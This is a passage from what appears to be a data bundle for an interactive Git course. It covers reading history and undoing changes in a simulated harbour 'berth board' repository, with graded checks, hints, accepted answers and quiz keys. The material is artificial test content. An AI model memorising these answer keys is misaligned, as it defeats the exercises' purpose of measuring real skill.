<p>The commands, their output and the repository format are those of Git 2.43. The window <strong>Repo Graph</strong> belongs to the simulation. Real programs of this kind exist too, for example <code>gitk</code>, or the source control view of a code editor.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Basics-Getting-a-Git-Repository" target="_blank" rel="noopener noreferrer">Pro Git, chapter 2: Git Basics</a></li>
<li><a href="https://git-scm.com/docs/gitignore" target="_blank" rel="noopener noreferrer">The manual of gitignore</a></li>
<li><a href="https://cbea.ms/git-commit/" target="_blank" rel="noopener noreferrer">How to Write a Git Commit Message</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"02-reading-history",title:"Reading history",summary:"Ask a repository who changed what, when and why, and find one line in years of work.",track:"core",difficulty:"beginner",estimated_minutes:40,tags:["git","log","show","blame","history"],objectives:["Read git log in several forms","Look at old versions of a file","Filter by person","time","file and text","Find who wrote a line and why"],standards:{nist:["SP 800-218"],mitre_attack:["T1213.003"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","gitgraph","files","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: Paige Riley",body:"Welcome to the berth board! Three of us have worked on it. Please have a look around in the history before you change anything. It answers most questions.",icon:"report"},git:{repos:[{path:"/home/learner/berth-board",days:1,steps:[{c:"Add the berth list",by:"mary",days:70,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Gannet,2026-09-04
3,free,
4,free,
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`}},{c:"Add a script that prints the board",by:"paige",days:66,f:{"show.sh":{mode:"100755",data:`#!/usr/bin/env bash
# Prints the berth board as a table
set -euo pipefail
cd "$(dirname "$0")"
. ./settings.ini
column -t -s, berths.csv
`},"settings.ini":`title="Berth board"
refresh=60
`}},{c:"Describe the script in the readme",by:"paige",days:65,a:{"README.md":"\nPrint the board with `./show.sh`.\n"}},{c:"Add berths 5 and 6",by:"martin",days:58,a:{"berths.csv":`5,Petrel,2026-09-20
6,free,
`}},{t:"v1.0",msg:"First version for the harbour office",by:"mary"},{c:"Add the phone number of the harbour office",by:"martin",days:49,a:{"README.md":`
Questions: harbour office, +44 20 7946 0917
`}},{c:`Refresh every 30 seconds

The night shift complained that ships appear too late.
Half a minute is still easy for the server.`,by:"lily",days:40,r:{"settings.ini":["refresh=60","refresh=30"]}},{c:"Rename settings.ini to board.conf",by:"paige",days:37,mv:{"settings.ini":"board.conf"},r:{"show.sh":["settings.ini","board.conf"]}},{c:"Move Gannet to berth 6",by:"mary",days:30,r:{"berths.csv":[["2,Gannet,2026-09-04","2,Sandpiper,2026-10-19"],["6,free,","6,Gannet,2026-10-19"]]}},{c:"Remove the phone number, it is on the intranet",by:"mary",days:24,r:{"README.md":[`
Questions: harbour office, +44 20 7946 0917
`,""]}},{c:"Show the time below the board",by:"martin",days:15,a:{"show.sh":`echo "As of $(date '+%F %T')"
`}},{t:"v2.0",msg:"The version with the time",by:"mary"},{c:"Add a timeout for the display in the hall",by:"paige",days:6,a:{"board.conf":`timeout=5
`}},{c:"Move Kestrel to berth 3",by:"learner",days:5,r:{"berths.csv":["3,free,","3,Kestrel,2026-11-13"]}},{c:`Raise the timeout to 30

The display in the hall has a slow network. With 5 seconds
it went black several times a day.`,by:"lily",days:3,r:{"board.conf":["timeout=5","timeout=30"]}},{c:"Add berth 7",by:"mary",days:1.2,a:{"berths.csv":`7,Cormorant,2026-11-17
`}}]}]}},checks:[{id:"count",title:"How many commits does this repository have?",type:"answer_submitted",prompt:"Number",accept:["14"],see:{t:"The log",id:"s-the-log"},near:[{k:"cmd",re:"^git log$",fl:"",html:"That works too, but is long. Press <code>q</code> to leave the pager, and try <code>git log --oneline</code>."}],hints:["Print the log with one line per commit, then count the lines.","<code>git log --oneline</code> gives one line per commit. <code>wc -l</code> counts lines.","<code>git log --oneline | wc -l</code> prints <strong>14</strong>."],learnHtml:"The number of commits tells you at once what kind of project you see: a weekend experiment or years of work. The Repo Graph window shows the same commits as a picture.",answer:{v:"14"},titleHtml:"How many commits does this repository have?"},{id:"last",title:"Who made the newest commit?",type:"answer_submitted",prompt:"Name",accept:["Mary Oakley","Mary"],see:{t:"The log",id:"s-the-log"},near:[{k:"ans",v:"mary@harbourline.lab",html:"That is the address. The name stands in front of it."}],hints:["Limit the log to one commit.","<code>git log -1</code>","The author is <strong>Mary Oakley</strong>."],learnHtml:"The log starts with the newest commit. With <code>-1</code> you see only that one, with author, date and message.",answer:{v:"Mary Oakley"},titleHtml:"Who made the newest commit?"},{id:"show",title:"Look into the commit Rename settings.ini to board.conf. Which other file was changed in it?",type:"answer_submitted",prompt:"File name",accept:["show.sh"],see:{t:"Look into a commit",id:"s-look-into-a-commit"},near:[{k:"ans",v:"board.conf",html:"That is the renamed file itself. Which other file is in the same commit?"},{k:"ans",v:"settings.ini",html:"That is the old name of the renamed file. Which other file is in the same commit?"}],hints:["First find the hash of the commit in <code>git log --oneline</code>. Then open it.","<code>git show</code>, a space and the first characters of the hash. With <code>--stat</code> you see only the file names.","<code>git show --stat</code> with that hash lists the rename and <strong>show.sh</strong>."],learnHtml:"A commit is one step, and all files that belong to that step are in it. When a file is renamed, other files that use its name must change too. A good commit does both at once.",answer:{v:"show.sh"},titleHtml:"Look into the commit Rename settings.ini to board.conf. Which other file was changed in it?"},{id:"old",title:"Which ship was at berth 2 in version `v1.0`?",type:"answer_submitted",prompt:"Ship",accept:["Gannet"],see:{t:"Look into a commit",id:"s-look-into-a-commit"},near:[{k:"cmd",re:"^cat berths",fl:"",html:"That is the file as it is today. You need the one from <code>v1.0</code>."},{k:"ans",v:"Sandpiper",html:"She is there today. Look at the version <code>v1.0</code>."}],hints:["The command is <code>git show</code>. It takes the tag and the file, joined with a colon.","<code>git show v1.0:berths.csv</code>","In v1.0, berth 2 was taken by <strong>Gannet</strong>."],learnHtml:"Tags are fixed names for versions. With <code>version:file</code> you can read any file in any version, without changing anything in your folder.",answer:{v:"Gannet"},titleHtml:"Which ship was at berth 2 in version <code>v1.0</code>?"},{id:"who",title:"How many commits are from Paige Riley?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Filter",id:"s-filter"},near:[{k:"cmd",re:"^git log --author",fl:"",html:"Right. Now count the lines, for example with <code>--oneline | wc -l</code>."}],hints:["There is an option called <code>--author</code>.","<code>git log --author=Paige --oneline</code>, and count the lines. Or let <code>git shortlog -sn</code> count for everybody.","<code>git shortlog -sn</code> shows <strong>4</strong> for Paige Riley."],learnHtml:"In an investigation, you often start with one person or one account: what did it touch? <code>--author</code> compares your text with the name and the address. Remember that both can be faked.",answer:{v:"4"},titleHtml:"How many commits are from Paige Riley?"},{id:"why",title:"Why does the board refresh every 30 seconds? Find the commit message. Who complained?",type:"answer_submitted",prompt:"Who",accept:["the night shift","night shift","nightshift"],see:{t:"Filter",id:"s-filter"},near:[{k:"cmd",re:"^git log -S",fl:"",html:"<code>-S</code> searches the changes. For words in the message, use <code>--grep</code>."},{k:"ans",v:"Lily Bright",html:"She made the change. Who asked for it? Read the text below the subject."}],hints:["Search the messages with <code>--grep</code>. A word like Refresh is enough.","<code>git log --grep=Refresh</code>, and read the whole message.","The message says that <strong>the night shift</strong> complained."],learnHtml:"The change itself shows that 60 became 30. Only the message says why. That is the reason to write a second paragraph when the reason is not obvious.",answer:{v:"the night shift"},titleHtml:"Why does the board refresh every 30 seconds? Find the commit message. Who complained?"},{id:"since",title:"How many commits were made after 10 November 2026?",detail:"Count from the end of that day.",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Filter",id:"s-filter"},near:[{k:"cmd",re:"--since=\\d+-\\d+-\\d+ \\d",fl:"",html:"A value with a space needs quotes: <code>--since=&quot;2026-11-10 23:59&quot;</code>."}],hints:["The option is <code>--since</code>. Its value is a date, for example <code>2026-11-10</code>.","<code>git log --oneline --since=&quot;2026-11-10 23:59&quot;</code>","Four lines, so the answer is <strong>4</strong>."],learnHtml:"Something broke on the 11th. What was changed since? A limit in time makes the list short. Without a time of day, Git uses the current time, so be exact when it matters.",answer:{v:"4"},titleHtml:"How many commits were made after 10 November 2026?",detailHtml:"Count from the end of that day."},{id:"name",title:"`board.conf` had another name before. Follow its history. In how many commits was this file touched, with both names?",type:"answer_submitted",prompt:"Number",accept:["5","five"],see:{t:"Filter",id:"s-filter"},near:[{k:"ans",v:"3",html:"That is the history under the new name only. Add <code>--follow</code>."},{k:"ans",v:"4",html:"Close. Add <code>--follow</code> and count every line, also the first commit of the old name."}],hints:["<code>git log -- board.conf</code> stops at the rename. An extra option goes on.","The option is <code>--follow</code>.","<code>git log --follow --oneline board.conf</code> prints <strong>5</strong> lines."],learnHtml:"Git does not store renames. It notices that a file disappeared while a very similar one appeared. <code>--follow</code> uses that to continue with the older name.",answer:{v:"5"},titleHtml:"<code>board.conf</code> had another name before. Follow its history. In how many commits was this file touched, with both names?"},{id:"tags",title:"Compare `v1.0` with `v2.0`. How many files are different?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Look into a commit",id:"s-look-into-a-commit"},near:[{k:"cmd",re:"^git diff v1.0 v2.0$",fl:"",html:"That is the full difference. <code>--stat</code> gives a summary with a count at the end."},{k:"ans",v:"4",html:"The rename is one file, not two. Look at the last line of <code>git diff v1.0 v2.0 --stat</code>."}],hints:["<code>git diff</code> with two names, and an option for a summary.","<code>git diff v1.0 v2.0 --stat</code>. The last line counts the files. A renamed file counts as one.","The summary says <strong>3</strong> files changed. The readme is not among them: the number was added and removed again."],learnHtml:"Before an update, you want to know what is different between two versions. <code>git diff</code> compares any two commits. For an overview, take the summary.",answer:{v:"3"},titleHtml:"Compare <code>v1.0</code> with <code>v2.0</code>. How many files are different?"},{id:"phone",title:"A phone number stood in the readme for a while. Search all commits for `7946`. What was the full number?",type:"answer_submitted",prompt:"Phone number",accept:["+44 20 7946 0917","/^(\\+44|0044) ?20 ?7946 ?0917$/"],see:{t:"Search the content",id:"s-search-the-content"},near:[{k:"cmd",re:"^(git )?grep",fl:"",html:"<code>grep</code> finds nothing, because the number is not in the current files any more. Search the history with <code>git log -S 7946 -p</code>."},{k:"cmd",re:"^git log -S ?7946$",fl:"",html:"You found the commits. Add <code>-p</code> to see their lines."},{k:"cmd",re:"^git log --grep",fl:"",html:"<code>--grep</code> searches the messages. Use <code>-S</code> for the content."}],hints:["<code>git log -S</code> followed by the text shows the commits that added or removed it.","Add <code>-p</code>, so that you also see the lines: <code>git log -S 7946 -p</code>.","The line was: Questions: harbour office, <strong>+44 20 7946 0917</strong>."],learnHtml:"This is how leaked data is found. The readme of today looks innocent, but the history remembers what stood there. A search over all commits takes less than a second, for you and for an attacker.",answer:{v:"+44 20 7946 0917"},titleHtml:"A phone number stood in the readme for a while. Search all commits for <code>7946</code>. What was the full number?"},{id:"blame",title:"Who wrote the line `timeout=30` in `board.conf`?",type:"answer_submitted",prompt:"Name",accept:["Lily Bright","Lily"],see:{t:"Who wrote this line?",id:"s-who-wrote-this-line"},near:[{k:"ans",v:"Paige Riley",html:"Paige added the timeout first. Who changed it to 30?"}],hints:["The command has an unfriendly name: <code>git blame</code>, followed by the file.","<code>git blame board.conf</code>, then look at the line with the timeout.","The line is by <strong>Lily Bright</strong>."],learnHtml:"<code>git blame</code> answers one question: which commit changed this line last? From there you go to the message and find the reason. Here the reason is a slow network in the hall.",answer:{v:"Lily Bright"},titleHtml:"Who wrote the line <code>timeout=30</code> in <code>board.conf</code>?"},{id:"alias",title:"Make the short command `git lg`, for a log with one line per commit, the graph and all branches. Then use it",type:"simulated_state",condition:"gitconfLike(global, alias.lg, /^!?(git )?log(?=.*--graph)(?=.*--oneline)(?=.*--all)/) && typed(/^git lg/)",see:{t:"An alias for long commands",id:"s-an-alias-for-long-commands"},near:[{k:"if",cond:"gitconfLike(global, alias.lg, /^git /)",html:"Leave out the word <code>git</code> in the value. Git adds it by itself."},{k:"if",cond:"gitconfLike(global, alias.lg, /log/) && !gitconfLike(global, alias.lg, /--all/)",html:"Almost. Add <code>--all</code>, so that you see every branch."},{k:"if",cond:"gitconfLike(global, alias.lg, /graph/)",html:"The alias is set. Try it: <code>git lg</code>."},{k:"cmd",re:"^alias ",fl:"",html:"That would be an alias of the shell. Git has its own: <code>git config --global alias.lg &quot;...&quot;</code>."}],hints:["The setting is called <code>alias.lg</code>. Its value is the command without the word git.","The value is <code>log --oneline --graph --all</code>, in quotes, because it has spaces.","<code>git config --global alias.lg &quot;log --oneline --graph --all&quot;</code>, then <code>git lg</code>."],learnHtml:"You will want this view many times a day. An alias saves the typing. It is an ordinary setting in your <code>~/.gitconfig</code>, so it works in all repositories.",answer:{cmds:['git config --global alias.lg "log --oneline --graph --all"',"git lg"]},titleHtml:"Make the short command <code>git lg</code>, for a log with one line per commit, the graph and all branches. Then use it"}],flags:[],quiz:[{id:"q1",prompt:"What does `git log -p` add to the log?",options:["The passwords","The parents of each commit","Only pull requests","The changed lines of each commit"],correct:3,explanation:"`-p` stands for patch. It prints the difference below each commit. `--stat` prints only a summary per file.",promptHtml:"What does <code>git log -p</code> add to the log?",optionsHtml:["The passwords","The parents of each commit","Only pull requests","The changed lines of each commit"],explHtml:"<code>-p</code> stands for patch. It prints the difference below each commit. <code>--stat</code> prints only a summary per file."},{id:"q2",prompt:"`git log -S token` finds commits ...",options:["that add or remove the word `token` in a file","that are signed with the key `token`","that were made by a user called `token`","that have the word `token` somewhere in the message"],correct:0,explanation:"So it finds the commit that brought the word in, and the one that took it out. For words in messages, use `--grep`.",promptHtml:"<code>git log -S token</code> finds commits ...",optionsHtml:["that add or remove the word <code>token</code> in a file","that are signed with the key <code>token</code>","that were made by a user called <code>token</code>","that have the word <code>token</code> somewhere in the message"],explHtml:"So it finds the commit that brought the word in, and the one that took it out. For words in messages, use <code>--grep</code>."},{id:"q3",prompt:"A password was removed from a file two years ago. Who can still read it?",options:["Only the author, on the first computer","Nobody, not even the author of the commit","Only administrators","Everybody who can read the repository"],correct:3,explanation:"Old versions stay in the history. `git log -p -S password` shows them in seconds. Attackers do the same.",promptHtml:"A password was removed from a file two years ago. Who can still read it?",optionsHtml:["Only the author, on the first computer","Nobody, not even the author of the commit","Only administrators","Everybody who can read the repository"],explHtml:"Old versions stay in the history. <code>git log -p -S password</code> shows them in seconds. Attackers do the same."},{id:"q4",prompt:"`git blame` shows the name of a colleague next to a strange line. What do you know now?",options:["Who had the idea","Who changed this line last, and in which commit","Who reviewed the change and approved it","Who is guilty of the bug that you are looking for"],correct:1,explanation:"Perhaps they only moved it or fixed the spaces. Read the commit, then ask kindly.",promptHtml:"<code>git blame</code> shows the name of a colleague next to a strange line. What do you know now?",optionsHtml:["Who had the idea","Who changed this line last, and in which commit","Who reviewed the change and approved it","Who is guilty of the bug that you are looking for"],explHtml:"Perhaps they only moved it or fixed the spaces. Read the commit, then ask kindly."},{id:"q5",prompt:"What does `HEAD~2` mean?",options:["Version 2.0","Two commits before the current one","The second branch","The second line of the file"],correct:1,explanation:"You can use it wherever Git expects a commit: `git show HEAD~2`, `git diff HEAD~2`.",promptHtml:"What does <code>HEAD~2</code> mean?",optionsHtml:["Version 2.0","Two commits before the current one","The second branch","The second line of the file"],explHtml:"You can use it wherever Git expects a commit: <code>git show HEAD~2</code>, <code>git diff HEAD~2</code>."}],groups:[{title:"The log",checks:["count","last","show","old"]},{title:"Filters",checks:["who","why","since","name"]},{title:"Search and compare",checks:["tags","phone","blame","alias"]}],walk:`<ol>
<li>Count the commits.</li>
<li>Look at the newest one.</li>
<li>Open the commit with the rename.</li>
<li>Read a file as it was in <code>v1.0</code>.</li>
<li>Count the commits of one author.</li>
<li>Search the messages.</li>
<li>Filter by date.</li>
<li>Follow a file through its rename.</li>
<li>Compare two tags.</li>
<li>Search the content of all commits.</li>
<li>Ask who wrote a line.</li>
<li>Make an alias.</li>
</ol>
`,lessonHtml:`<p>A repository is a diary. It knows who changed each line, when, and with a good message also why. When something breaks, when you review code, or when you search for a leaked password, you ask the history first.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Read <code>git log</code> in its most useful forms</li>
<li>Look into one commit, and at files as they were</li>
<li>Filter by person, message, time, file and content</li>
<li>Find out who wrote a line, and why</li>
</ul>
<h2 id="s-the-log">The log</h2>
<p><code>git log</code> prints the commits, newest first. In a long log you are in a <strong>pager</strong>: Space goes down, <code>b</code> goes up, <code>/word</code> searches, <code>q</code> leaves.</p>
<pre><code>commit 5a0e3f27c1f0... (HEAD -&gt; main, tag: v2.0)
Author: Mary Oakley &lt;mary@harbourline.lab&gt;
Date:   Mon Nov 16 08:02:11 2026 +0000

    Add berth 7
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Effect</th>
</tr>
</thead>
<tbody><tr>
<td><code>--oneline</code></td>
<td>one line per commit</td>
</tr>
<tr>
<td><code>-5</code> or <code>-n 5</code></td>
<td>only the newest five</td>
</tr>
<tr>
<td><code>--stat</code></td>
<td>which files, how many lines</td>
</tr>
<tr>
<td><code>-p</code></td>
<td>the changes themselves</td>
</tr>
<tr>
<td><code>--graph</code></td>
<td>draws branches</td>
</tr>
<tr>
<td><code>--all</code></td>
<td>all branches, not only the current one</td>
</tr>
<tr>
<td><code>--reverse</code></td>
<td>oldest first</td>
</tr>
<tr>
<td><code>--format=&quot;%h %an %s&quot;</code></td>
<td>your own layout: short hash, author, subject</td>
</tr>
</tbody></table></div>
<p>Counting: <code>git log --oneline | wc -l</code>, or <code>git rev-list --count HEAD</code>.</p>
<p>There are two dates in each commit: the <strong>author date</strong> (when the change was written) and the <strong>committer date</strong> (when it was put into this history). Both come from the clock of the computer and can be set to anything. Do not treat them as proof.</p>
<h2 id="s-names-for-commits">Names for commits</h2>
<p>Every command that wants a commit accepts any of these:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>5a0e3f2</code></td>
<td>the start of the hash, at least 4 characters</td>
</tr>
<tr>
<td><code>HEAD</code> or <code>@</code></td>
<td>where you are now</td>
</tr>
<tr>
<td><code>HEAD~1</code>, <code>HEAD~3</code></td>
<td>one, three commits before</td>
</tr>
<tr>
<td><code>v1.0</code></td>
<td>a <strong>tag</strong>: a fixed name for a version</td>
</tr>
<tr>
<td><code>main</code></td>
<td>the newest commit of a branch</td>
</tr>
<tr>
<td><code>v1.0..HEAD</code></td>
<td>a range: everything after v1.0 up to now</td>
</tr>
</tbody></table></div>
<h2 id="s-look-into-a-commit">Look into a commit</h2>
<pre><code class="language-bash">git show 5a0e3f2             # message and changes
git show 5a0e3f2 --stat      # only which files
git show v1.0:berths.csv     # one file, as it was in v1.0
git diff v1.0 v2.0           # everything that is different between two versions
git diff v1.0 v2.0 --stat    # the same, as a summary
git diff v1.0 v2.0 -- berths.csv
</code></pre>
<p>The double dash <code>--</code> separates commits from paths. You need it when a name could be both.</p>
<h2 id="s-filter">Filter</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>What did Paige do?</td>
<td><code>git log --author=Paige</code></td>
</tr>
<tr>
<td>Which message mentions the display?</td>
<td><code>git log --grep=display -i</code></td>
</tr>
<tr>
<td>What happened this month?</td>
<td><code>git log --since=2026-11-01 --until=2026-11-30</code></td>
</tr>
<tr>
<td>What happened in the last two weeks?</td>
<td><code>git log --since=&quot;2 weeks ago&quot;</code></td>
</tr>
<tr>
<td>When was this file changed?</td>
<td><code>git log -- board.conf</code></td>
</tr>
<tr>
<td>Also before it was renamed?</td>
<td><code>git log --follow board.conf</code></td>
</tr>
<tr>
<td>Who made how many commits?</td>
<td><code>git shortlog -sn</code></td>
</tr>
</tbody></table></div>
<p>If you give <code>--since</code> a date without a time, Git takes the current time of day. Write <code>&quot;2026-11-10 00:00&quot;</code> when it matters. Several filters together must all match.</p>
<h2 id="s-search-the-content">Search the content</h2>
<p><code>git log</code> can also search in the changes themselves. This is called the <strong>pickaxe</strong>, and it is the tool for finding leaked secrets.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Finds commits</th>
</tr>
</thead>
<tbody><tr>
<td><code>git log -S 7946</code></td>
<td>that added or removed the text 7946</td>
</tr>
<tr>
<td><code>git log -G &#39;key *= *&#39;</code></td>
<td>in which a changed line matches the pattern</td>
</tr>
<tr>
<td><code>git log -S 7946 -p --all</code></td>
<td>the same, on all branches, with the changes</td>
</tr>
</tbody></table></div>
<p><code>git grep word</code> searches only the files of the current version. That is fast, but blind for everything that was deleted. <strong>Deleted is not gone</strong>: a phone number, a password or a customer list that was committed once stays in the history until somebody rewrites it (lab 13).</p>
<h2 id="s-who-wrote-this-line">Who wrote this line?</h2>
<p><code>git blame file</code> puts the last change in front of each line:</p>
<pre><code>09276495 settings.ini (Paige Riley 2026-09-13 09:14:06 +0000 1) title=&quot;Berth board&quot;
f6b13d96 settings.ini (Lily Bright 2026-10-09 09:14:06 +0000 2) refresh=30
fb8d83fd board.conf   (Lily Bright 2026-11-15 09:14:06 +0000 3) timeout=30
</code></pre>
<p>The second column appears when the file had another name in that commit. A <code>^</code> in front of a hash (try <code>git blame berths.csv</code>) marks lines that are unchanged since the very first commit of the repository. With <code>-L 10,20</code> you see only some lines, with <code>-w</code> changes of spaces are ignored. Then read the whole commit with <code>git show</code>: the message often has the reason. The name of the command sounds harsher than it is. The answer is usually: it was me, last year.</p>
<h2 id="s-an-alias-for-long-commands">An alias for long commands</h2>
<p>An <strong>alias</strong> is your own short name. This one is in the configuration of half the world:</p>
<pre><code class="language-bash">git config --global alias.lg &quot;log --oneline --graph --all&quot;
git lg
</code></pre>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>All options of this lesson work as in the real Git 2.43. In the window Repo Graph you can click a commit and see its change.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Basics-Viewing-the-Commit-History" target="_blank" rel="noopener noreferrer">Pro Git: Viewing the Commit History</a></li>
<li><a href="https://git-scm.com/book/en/v2/Git-Tools-Searching" target="_blank" rel="noopener noreferrer">Pro Git: Searching</a></li>
<li><a href="https://git-scm.com/docs/git-log" target="_blank" rel="noopener noreferrer">The manual of git log</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"03-undo",title:"Undo almost anything",summary:"Take back a wrong change, a wrong commit and a wrong undo, and know which commands can really destroy work.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["git","restore","reset","revert","reflog","stash"],objectives:["Choose the right command for each kind of undo","Correct the newest commit","Undo a published commit safely","Find lost commits in the reflog","Put unfinished work aside"],standards:{nist:["SP 800-218"],cwe:["CWE-212"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","gitgraph","editor","files","guide"],open:["gitgraph","terminal"],banner:!1,notify:{title:"From: you, last Friday",body:"Sorry. I was tired. The berth list looks strange, a private note is staged, and the last commit has a typo. The other two folders are not better. Please clean up before Mary looks.",icon:"report"},git:{show:"/home/learner/berth-board",repos:[{path:"/home/learner/berth-board",steps:[{c:"Add the berth list",by:"mary",days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,Kestrel,2026-11-13
4,free,
`,"board.conf":`title="Berth board"
refresh=30
timeout=30
`}},{c:"Add the tide table for November",by:"paige",days:20,f:{"tides.csv":`date,high,low
2026-11-16,04:12,10:31
2026-11-17,05:02,11:19
2026-11-18,05:58,12:14
2026-11-19,07:01,13:20
`}},{c:"Set the timeout to 3 seconds",by:"martin",days:9,r:{"board.conf":["timeout=30","timeout=3"]}},{c:"Remove files that nobody needs",by:"martin",days:8,f:{"tides.csv":null}},{c:"Add a script that prints the board",by:"paige",days:6,f:{"show.sh":{mode:"100755",data:`#!/usr/bin/env bash
column -t -s, berths.csv
`},".gitignore":`*.log
`}},{c:"Fix brth 4",by:"learner",days:4.7,r:{"berths.csv":["4,free,","4,Cormorant,2026-11-13"]}}],stage:{"private-notes.txt":`Ask Mary about the raise.
Door code of the office: 4471
`},work:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
asdfasdf
4,,,,,
`,"copy1.tmp":`x
`,"copy2.tmp":`x
`,"try/out.tmp":`x
`,"debug.log":`2026-11-13 17:59 tired
`}},{path:"/home/learner/crane-plan",steps:[{c:"Add the crane list",by:"paige",days:30,f:{"cranes.csv":`crane,berth
A,1
B,3
`,"shifts.txt":`early: Martin
late: Lily
`}},{c:"Update",by:"learner",days:4.6,r:{"cranes.csv":["B,3","B,4"],"shifts.txt":["late: Lily","late: Paige"]}}]},{path:"/home/learner/tide-table",steps:[{c:"Print the tide table",by:"learner",days:12,f:{"tides.sh":`#!/usr/bin/env bash
column -t -s, tides.csv
`,"tides.csv":`date,high,low
2026-11-18,05:58,12:14
`}},{c:"Try the times in red",by:"learner",days:4.55,a:{"tides.sh":`# red
`}},{c:"Calculate the depth at the gate",by:"learner",days:4.52,f:{"depth.sh":`#!/usr/bin/env bash
# depth at the harbour gate in metres
echo $(( $1 + 4 ))
`}},{c:"Try bigger numbers",by:"learner",days:4.5,a:{"tides.sh":`# bigger
`}}]}]}},checks:[{id:"file",title:"`berths.csv` was damaged on Friday, and the damage is not committed. Bring back the committed version",type:"simulated_state",condition:"has(/home/learner/berth-board/berths.csv, /^3,Kestrel/m) && !changed(/home/learner/berth-board, berths.csv)",see:{t:"Files and staging area",id:"s-files-and-staging-area"},near:[{k:"cmd",re:"^git restore --staged berths",fl:"",html:"That empties the staging area only. Leave out <code>--staged</code>."},{k:"cmd",re:"^git reset --hard",fl:"",html:"That works, but it also threw away everything else, also the staged note. <code>git restore berths.csv</code> touches one file."}],hints:["<code>git status</code> tells you the command, in brackets.","The command is <code>git restore</code>, with the name of the file.","<code>git restore berths.csv</code>"],learnHtml:"The damage is only in your folder. The last commit still has the good version. Look at <code>git diff</code> before you restore: these changes will be gone for good.",answer:{cmds:["git diff berths.csv","git restore berths.csv"]},titleHtml:"<code>berths.csv</code> was damaged on Friday, and the damage is not committed. Bring back the committed version"},{id:"unst",title:"`private-notes.txt` is staged. Take it out of the staging area, but keep the file on the disk",type:"simulated_state",condition:"exists(/home/learner/berth-board/private-notes.txt) && untracked(/home/learner/berth-board, private-notes.txt)",see:{t:"Files and staging area",id:"s-files-and-staging-area"},near:[{k:"if",cond:"gone(/home/learner/berth-board/private-notes.txt)",html:"The file is gone from the disk. Make it again: <code>echo &quot;Door code&quot; &gt; private-notes.txt</code>."},{k:"if",cond:"tracked(/home/learner/berth-board, private-notes.txt) && !staged(/home/learner/berth-board, private-notes.txt)",html:"Now it is even committed. Take it out: <code>git rm --cached private-notes.txt</code>, then <code>git commit --amend --no-edit</code>."}],hints:["Use the same command as before, with an option for the area.","The option is <code>--staged</code>.","<code>git restore --staged private-notes.txt</code>"],learnHtml:"The note has a door code in it. It was staged with a careless <code>git add .</code>, and the next commit would have published it. Unstaging does not touch the file itself.",answer:{cmds:["git restore --staged private-notes.txt"]},titleHtml:"<code>private-notes.txt</code> is staged. Take it out of the staging area, but keep the file on the disk"},{id:"amend",title:"The newest commit says Fix brth 4. Correct the message, without an extra commit",type:"simulated_state",condition:"msgLike(/home/learner/berth-board, HEAD, /berth 4/i) && onlyfiles(/home/learner/berth-board, HEAD, berths.csv) && msgLike(/home/learner/berth-board, HEAD~1, /prints the board/)",see:{t:"Amend: correct the newest commit",id:"s-amend-correct-the-newest-commit"},near:[{k:"if",cond:"msgLike(/home/learner/berth-board, HEAD~1, /brth/)",html:"You made an extra commit. Take it back with <code>git reset --soft HEAD~1</code>, then use <code>git commit --amend -m &quot;Fix berth 4&quot;</code>."},{k:"if",cond:"msgLike(/home/learner/berth-board, HEAD, /berth 4/i) && !onlyfiles(/home/learner/berth-board, HEAD, berths.csv)",html:"The message is right, but another file slipped in. Take it out with <code>git rm --cached</code>, and amend again."}],hints:["<code>git commit</code> has an option that replaces the newest commit.","The option is <code>--amend</code>. With <code>-m</code> you give the new message.","<code>git commit --amend -m &quot;Fix berth 4&quot;</code>"],learnHtml:"The commit is only on your computer, so you may replace it. Amend makes a new commit in its place. Look at the hash before and after: it is different.",answer:{cmds:['git commit --amend -m "Fix berth 4"']},titleHtml:"The newest commit says Fix brth 4. Correct the message, without an extra commit"},{id:"find",title:"The tide table `tides.csv` is missing. In which commit was it deleted? Give the short hash",detail:"`git log -- tides.csv` also works for files that are gone.",type:"answer_submitted",prompt:"Hash",accept:["395639c"],see:{t:"Files and staging area",id:"s-files-and-staging-area"},near:[{k:"cmd",re:"^git log --oneline tides.csv",fl:"",html:"Git is unsure whether that is a branch or a file, because the file is gone. Put two dashes in front: <code>git log --oneline -- tides.csv</code>."}],hints:["<code>git log --oneline</code> with the path. Two dashes in front of the path tell Git that you mean a file.","<code>git log --oneline -- tides.csv</code>. The first line is the deletion.","The newest line is Remove files that nobody needs, with the hash <strong>395639c</strong>."],learnHtml:"A deleted file still has a history. <code>git log</code> with the path shows all commits that touched it. The newest of them is the one that deleted it.",answer:{v:"395639c"},titleHtml:"The tide table <code>tides.csv</code> is missing. In which commit was it deleted? Give the short hash",detailHtml:"<code>git log -- tides.csv</code> also works for files that are gone."},{id:"bring",title:"Bring `tides.csv` back from the commit before that, and commit it",type:"simulated_state",condition:"fileLike(/home/learner/berth-board, HEAD, tides.csv, /2026-11-19,07:01/)",see:{t:"Files and staging area",id:"s-files-and-staging-area"},near:[{k:"if",cond:"exists(/home/learner/berth-board/tides.csv) && nointree(/home/learner/berth-board, 